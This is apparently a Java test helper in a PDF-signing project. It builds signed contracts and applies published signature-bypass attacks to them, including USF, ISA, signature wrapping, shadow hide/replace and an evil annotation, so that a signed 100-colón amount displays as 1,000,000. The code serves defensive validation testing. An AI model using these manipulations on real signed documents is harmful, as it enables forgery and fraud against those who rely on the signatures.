package io.github.keynercm.firmador.adapter.dss;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.io.UncheckedIOException;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import org.apache.pdfbox.Loader;
import org.apache.pdfbox.cos.COSArray;
import org.apache.pdfbox.cos.COSBase;
import org.apache.pdfbox.cos.COSDictionary;
import org.apache.pdfbox.cos.COSName;
import org.apache.pdfbox.cos.COSObject;
import org.apache.pdfbox.cos.COSStream;
import org.apache.pdfbox.pdmodel.PDDocument;
import org.apache.pdfbox.pdmodel.PDPage;
import org.apache.pdfbox.pdmodel.PDResources;
import org.apache.pdfbox.pdmodel.common.PDRectangle;
import org.apache.pdfbox.pdmodel.common.PDStream;
import org.apache.pdfbox.pdmodel.font.PDType1Font;
import org.apache.pdfbox.pdmodel.font.Standard14Fonts;
import org.apache.pdfbox.pdmodel.graphics.form.PDFormXObject;
import org.apache.pdfbox.pdmodel.interactive.annotation.PDAnnotationWidget;
import org.apache.pdfbox.pdmodel.interactive.form.PDAcroForm;
import org.apache.pdfbox.pdmodel.interactive.form.PDTextField;

/**
 * Documentos de prueba y manipulaciones posteriores a la firma que reproducen las clases de ataque
 * publicadas en pdf-insecurity.org (Mladenov et al., CCS 2019; Mainka et al., NDSS 2021).
 *
 * <p>Los documentos se construyen aquí, no se descargan: cada ataque parte de un PDF firmado con la
 * PKI de prueba y cambia solo lo que el ataque cambia. El texto {@value #BENIGN} es lo que el
 * firmante ve; {@value #MALICIOUS} es lo que el atacante quiere que se vea después.
 */
final class PdfAttacks {

  static final String BENIGN = "Monto autorizado: 100 colones";
  static final String MALICIOUS = "Monto autorizado: 1 000 000 colones";

  private static final COSName FONT = COSName.getPDFName("F1");
  private static final COSName COVER = COSName.getPDFName("Cubre");
  private static final COSName SHADOW = COSName.getPDFName("FdSombra");
  private static final String FIELD = "monto";
  private static final Pattern NUMBER = Pattern.compile("\\d+");

  private PdfAttacks() {}

  // ---------------------------------------------------------------------------------------------
  // Documentos antes de firmar
  // ---------------------------------------------------------------------------------------------

  /** Una página con el monto que el firmante aprueba. */
  static byte[] contract() {
    return build(
        (document, page) -> setContents(document, page, text(72, 700, BENIGN)), false, false);
  }

  /**
   * Preparado para el ataque <em>shadow hide</em>: el monto malicioso ya está en la página, tapado
   * por un rectángulo blanco (un XObject) sobre el que se escribe el monto benigno.
   */
  static byte[] contractWithHiddenAmount() {
    return build(
        (document, page) -> {
          PDFormXObject cover = new PDFormXObject(document);
          cover.setBBox(new PDRectangle(612, 792));
          cover.setResources(fontResources());
          write(cover.getCOSObject(), "1 1 1 rg 60 690 400 30 re f\n" + text(72, 700, BENIGN));
          page.getResources().put(COVER, cover);
          setContents(document, page, text(72, 700, MALICIOUS) + "/" + COVER.getName() + " Do\n");
        },
        false,
        false);
  }

  /**
   * Preparado para el ataque <em>shadow replace</em>: el monto es un campo de formulario sin texto
   * de fondo, que se puede «llenar» después de la firma.
   */
  static byte[] contractWithAmountField() {
    return contractWithAmountField(1);
  }

  /**
   * Como {@link #contractWithAmountField()}, con páginas de anexo hasta llegar a {@code pages}.
   *
   * @param pages páginas del documento
   */
  static byte[] contractWithAmountField(int pages) {
    return build(
        (document, page) -> {
          setContents(document, page, "");
          for (int number = 2; number <= pages; number++) {
            PDPage annex = new PDPage(PDRectangle.LETTER);
            annex.setResources(fontResources());
            setContents(document, annex, text(72, 700, "Anexo " + number));
            document.addPage(annex);
          }
        },
        true,
        false);
  }

  /**
   * Preparado para el ataque <em>shadow hide-and-replace</em>: además de la página benigna, el
   * archivo firmado ya trae un árbol de páginas con el monto malicioso, sin usar.
   */
  static byte[] contractWithShadowPages() {
    return build(
        (document, page) -> setContents(document, page, text(72, 700, BENIGN)), false, true);
  }

  // ---------------------------------------------------------------------------------------------
  // Ataques a un documento ya firmado
  // ---------------------------------------------------------------------------------------------

  /** USF: el valor de la firma se reemplaza por ceros, conservando el largo y el rango. */
  static byte[] usfZeroedContents(byte[] signed) {
    String pdf = latin1(signed);
    int byteRange = pdf.indexOf("/ByteRange");
    int objectStart = pdf.lastIndexOf(" obj", byteRange);
    int start = pdf.indexOf("/Contents <", objectStart) + "/Contents <".length();
    int end = pdf.indexOf('>', start);
    return replace(signed, start, "0".repeat(end - start));
  }

  /** USF: la entrada {@code /ByteRange} desaparece (se le cambia el nombre, mismo largo). */
  static byte[] usfMissingByteRange(byte[] signed) {
    int start = latin1(signed).indexOf("/ByteRange");
    return replace(signed, start, "/ByteRangX");
  }

  /** USF: el rango firmado se vacía ({@code [0 0 0 0]}, con relleno para no mover nada). */
  static byte[] usfEmptyByteRange(byte[] signed) {
    String pdf = latin1(signed);
    int open = pdf.indexOf('[', pdf.indexOf("/ByteRange"));
    int close = pdf.indexOf(']', open);
    String empty = "0 0 0 0";
    return replace(signed, open + 1, empty + " ".repeat(close - open - 1 - empty.length()));
  }

  /** ISA: un guardado incremental normal reemplaza el contenido de la página. */
  static byte[] isaReplacedContent(byte[] signed) {
    return incremental(
        signed, document -> setContents(document, document.getPage(0), text(72, 700, MALICIOUS)));
  }

  /**
   * ISA sin tabla xref ni trailer: al final se redefine el objeto del contenido de la página.
   * Algunos lectores lo toman al reconstruir el archivo; el lector que respeta {@code startxref} lo
   * ignora.
   */
  static byte[] isaWithoutXref(byte[] signed) {
    int number;
    try (PDDocument document = Loader.loadPDF(signed)) {
      COSBase contents = document.getPage(0).getCOSObject().getItem(COSName.CONTENTS);
      number = (int) ((COSObject) contents).getKey().getNumber();
    } catch (IOException e) {
      throw new UncheckedIOException(e);
    }
    String body = text(72, 700, MALICIOUS);
    String object =
        "\n"
            + number
            + " 0 obj\n<< /Length "
            + body.length()
            + " >>\nstream\n"
            + body
            + "\nendstream\nendobj\n";
    return concat(signed, object.getBytes(StandardCharsets.ISO_8859_1));
  }

  /**
   * SWA: el valor de la última firma se acorta y, dentro del hueco que el rango firmado excluye, se
   * esconde una revisión nueva (contenido, xref y trailer) envuelta en una cadena. Al final del
   * archivo solo se agrega un {@code startxref} que apunta a esa xref escondida.
   */
  static byte[] swaWrappedRevision(byte[] signed) {
    String pdf = latin1(signed);
    int byteRange = pdf.lastIndexOf("/ByteRange");
    List<Integer> range =
        numbers(pdf.substring(pdf.indexOf('[', byteRange) + 1, pdf.indexOf(']', byteRange)));
    int gapStart = range.get(1);
    int gapEnd = range.get(2);
    String hex = pdf.substring(gapStart + 1, gapEnd - 1);
    String value = hex.substring(0, derHexLength(hex));

    int contentsNumber;
    int size;
    String root;
    int previous = numbers(pdf.substring(pdf.lastIndexOf("startxref"))).getFirst();
    try (PDDocument document = Loader.loadPDF(signed)) {
      COSBase contents = document.getPage(0).getCOSObject().getItem(COSName.CONTENTS);
      contentsNumber = (int) ((COSObject) contents).getKey().getNumber();
      COSDictionary trailer = document.getDocument().getTrailer();
      size = trailer.getInt(COSName.SIZE);
      COSObject rootObject = (COSObject) trailer.getItem(COSName.ROOT);
      root = rootObject.getKey().getNumber() + " " + rootObject.getKey().getGeneration() + " R";
    } catch (IOException e) {
      throw new UncheckedIOException(e);
    }

    String prefix = "<" + value + "> /FdEnvoltura (";
    int objectOffset = gapStart + prefix.length() + 1;
    String body = text(72, 700, MALICIOUS);
    String object =
        "\n"
            + contentsNumber
            + " 0 obj\n<< /Length "
            + body.length()
            + " >>\nstream\n"
            + body
            + "\nendstream\nendobj\n";
    int xrefOffset = gapStart + prefix.length() + object.length();
    String xref =
        "xref\n0 1\n0000000000 65535 f \n"
            + contentsNumber
            + " 1\n"
            + String.format(Locale.ROOT, "%010d", objectOffset)
            + " 00000 n \ntrailer\n<< /Size "
            + size
            + " /Root "
            + root
            + " /Prev "
            + previous
            + " >>\n";
    String wrapped = prefix + object + xref + ")";
    int room = gapEnd - gapStart;
    if (wrapped.length() > room) {
      throw new IllegalStateException("El hueco de la firma no alcanza para el ataque");
    }
    byte[] attacked = replace(signed, gapStart, wrapped + " ".repeat(room - wrapped.length()));
    return concat(
        attacked, ("startxref\n" + xrefOffset + "\n%%EOF\n").getBytes(StandardCharsets.ISO_8859_1));
  }

  /** Shadow hide: un guardado incremental vacía el XObject que tapaba el monto malicioso. */
  static byte[] shadowHide(byte[] signed) {
    return incremental(
        signed,
        document -> {
          PDPage page = document.getPage(0);
          COSStream cover = page.getResources().getXObject(COVER).getCOSObject();
          write(cover, "");
          cover.setNeedToBeUpdated(true);
        });
  }

  /** Shadow replace: el campo de formulario se «llena» con el monto malicioso. */
  static byte[] shadowReplace(byte[] signed) {
    return incremental(
        signed,
        document -> {
          PDAcroForm form = document.getDocumentCatalog().getAcroForm();
          PDTextField field = (PDTextField) form.getField(FIELD);
          field.setValue(MALICIOUS);
          field.getCOSObject().setNeedToBeUpdated(true);
          form.getCOSObject().setNeedToBeUpdated(true);
          for (PDAnnotationWidget widget : field.getWidgets()) {
            widget.getCOSObject().setNeedToBeUpdated(true);
            widget.getAppearance().getCOSObject().setNeedToBeUpdated(true);
            widget.getAppearance().getNormalAppearance().getCOSObject().setNeedToBeUpdated(true);
          }
        });
  }

  /** Shadow hide-and-replace: solo cambia la referencia del catálogo al árbol de páginas. */
  static byte[] shadowHideAndReplace(byte[] signed) {
    return incremental(
        signed,
        document -> {
          COSDictionary catalog = document.getDocumentCatalog().getCOSObject();
          catalog.setItem(COSName.PAGES, catalog.getItem(SHADOW));
          catalog.setNeedToBeUpdated(true);
        });
  }

  /** EAA: se agrega una anotación de texto libre que tapa el monto con el malicioso. */
  static byte[] evilAnnotation(byte[] signed) {
    return incremental(
        signed,
        document -> {
          PDPage page = document.getPage(0);
          COSStream appearance = new COSStream();
          appearance.setItem(COSName.TYPE, COSName.XOBJECT);
          appearance.setItem(COSName.SUBTYPE, COSName.FORM);
          appearance.setItem(COSName.BBOX, new PDRectangle(400, 30).getCOSArray());
          COSDictionary resources = new COSDictionary();
          resources.setItem(COSName.FONT, fontResources().getCOSObject().getItem(COSName.FONT));
          appearance.setItem(COSName.RESOURCES, resources);
          write(appearance, "1 1 1 rg 0 0 400 30 re f\n" + text(12, 10, MALICIOUS));

          COSDictionary ap = new COSDictionary();
          ap.setItem(COSName.N, appearance);
          COSDictionary annotation = new COSDictionary();
          annotation.setItem(COSName.TYPE, COSName.ANNOT);
          annotation.setItem(COSName.SUBTYPE, COSName.getPDFName("FreeText"));
          annotation.setItem(COSName.RECT, new PDRectangle(60, 690, 400, 30).getCOSArray());
          annotation.setString(COSName.CONTENTS, MALICIOUS);
          annotation.setString(COSName.DA, "/F1 14 Tf 0 g");
          annotation.setInt(COSName.F, 4);
          annotation.setItem(COSName.AP, ap);

          COSArray annotations = page.getCOSObject().getCOSArray(COSName.ANNOTS);
          if (annotations == null) {
            annotations = new COSArray();
            page.getCOSObject().setItem(COSName.ANNOTS, annotations);
          }
          annotations.add(annotation);
          annotations.setNeedToBeUpdated(true);
          page.getCOSObject().setNeedToBeUpdated(true);
        });
  }

  /** Un comentario legítimo: una nota (ícono) agregada por un revisor después de firmar. */
  static byte[] stickyNote(byte[] signed) {
    return incremental(
        signed,
        document -> {
          PDPage page = document.getPage(0);
          COSDictionary annotation = new COSDictionary();
          annotation.setItem(COSName.TYPE, COSName.ANNOT);
          annotation.setItem(COSName.SUBTYPE, COSName.getPDFName("Text"));
          annotation.setItem(COSName.RECT, new PDRectangle(500, 740, 20, 20).getCOSArray());
          annotation.setString(COSName.CONTENTS, "Revisado");
          COSArray annotations = page.getCOSObject().getCOSArray(COSName.ANNOTS);
          if (annotations == null) {
            annotations = new COSArray();
            page.getCOSObject().setItem(COSName.ANNOTS, annotations);
          }
          annotations.add(annotation);
          annotations.setNeedToBeUpdated(true);
          page.getCOSObject().setNeedToBeUpdated(true);
        });
  }

  // ---------------------------------------------------------------------------------------------
  // Utilidades
  // ---------------------------------------------------------------------------------------------

  private interface PageBuilder {
    void build(PDDocument document, PDPage page) throws IOException;
  }

  private interface Change {
    void apply(PDDocument document) throws IOException;
  }

  private static byte[] build(PageBuilder builder, boolean amountField, boolean shadowPages) {
    try (PDDocument document = new PDDocument()) {
      PDPage page = new PDPage(PDRectangle.LETTER);
      page.setResources(fontResources());
      document.addPage(page);
      builder.build(document, page);
      if (amountField) {
        addAmountField(document, page);
      }
      if (shadowPages) {
        addShadowPages(document);
      }
      ByteArrayOutputStream out = new ByteArrayOutputStream();
      document.save(out);
      return out.toByteArray();
    } catch (IOException e) {
      throw new UncheckedIOException(e);
    }
  }

  private static void addAmountField(PDDocument document, PDPage page) throws IOException {
    PDAcroForm form = new PDAcroForm(document);
    document.getDocumentCatalog().setAcroForm(form);
    PDResources defaults = new PDResources();
    defaults.put(COSName.getPDFName("Helv"), new PDType1Font(Standard14Fonts.FontName.HELVETICA));
    form.setDefaultResources(defaults);
    form.setDefaultAppearance("/Helv 14 Tf 0 g");
    PDTextField field = new PDTextField(form);
    field.setPartialName(FIELD);
    form.getFields().add(field);
    PDAnnotationWidget widget = field.getWidgets().getFirst();
    widget.setRectangle(new PDRectangle(60, 690, 400, 30));
    widget.setPage(page);
    widget.setPrinted(true);
    page.getAnnotations().add(widget);
    field.setValue(BENIGN);
  }

  private static void addShadowPages(PDDocument document) {
    PDPage shadow = new PDPage(PDRectangle.LETTER);
    shadow.setResources(fontResources());
    setContents(document, shadow, text(72, 700, MALICIOUS));
    COSDictionary pages = new COSDictionary();
    pages.setItem(COSName.TYPE, COSName.PAGES);
    COSArray kids = new COSArray();
    kids.add(shadow);
    pages.setItem(COSName.KIDS, kids);
    pages.setInt(COSName.COUNT, 1);
    shadow.getCOSObject().setItem(COSName.PARENT, pages);
    document.getDocumentCatalog().getCOSObject().setItem(SHADOW, pages);
  }

  private static byte[] incremental(byte[] signed, Change change) {
    try (PDDocument document = Loader.loadPDF(signed)) {
      change.apply(document);
      ByteArrayOutputStream out = new ByteArrayOutputStream();
      document.saveIncremental(out);
      return out.toByteArray();
    } catch (IOException e) {
      throw new UncheckedIOException(e);
    }
  }

  private static void setContents(PDDocument document, PDPage page, String operators) {
    PDStream stream = new PDStream(document);
    write(stream.getCOSObject(), operators);
    page.setContents(stream);
    page.getCOSObject().setNeedToBeUpdated(true);
  }

  private static PDResources fontResources() {
    PDResources resources = new PDResources();
    resources.put(FONT, new PDType1Font(Standard14Fonts.FontName.HELVETICA));
    return resources;
  }

  private static String text(int x, int y, String value) {
    return "BT /F1 14 Tf " + x + " " + y + " Td (" + value + ") Tj ET\n";
  }

  private static void write(COSStream stream, String content) {
    try (OutputStream out = stream.createOutputStream()) {
      out.write(content.getBytes(StandardCharsets.ISO_8859_1));
    } catch (IOException e) {
      throw new UncheckedIOException(e);
    }
  }

  /** Largo en caracteres hexadecimales de la estructura DER al inicio de {@code hex}. */
  private static int derHexLength(String hex) {
    int first = Integer.parseInt(hex.substring(2, 4), 16);
    if (first < 0x80) {
      return (2 + first) * 2;
    }
    int bytes = first & 0x7f;
    int length = Integer.parseInt(hex.substring(4, 4 + bytes * 2), 16);
    return (2 + bytes + length) * 2;
  }

  private static List<Integer> numbers(String text) {
    List<Integer> numbers = new ArrayList<>();
    Matcher matcher = NUMBER.matcher(text);
    while (matcher.find()) {
      numbers.add(Integer.parseInt(matcher.group()));
    }
    return numbers;
  }

  private static String latin1(byte[] bytes) {
    return new String(bytes, StandardCharsets.ISO_8859_1);
  }

  private static byte[] replace(byte[] original, int offset, String replacement) {
    byte[] copy = original.clone();
    byte[] bytes = replacement.getBytes(StandardCharsets.ISO_8859_1);
    System.arraycopy(bytes, 0, copy, offset, bytes.length);
    return copy;
  }

  private static byte[] concat(byte[] first, byte[] second) {
    byte[] result = new byte[first.length + second.length];
    System.arraycopy(first, 0, result, 0, first.length);
    System.arraycopy(second, 0, result, first.length, second.length);
    return result;
  }
}
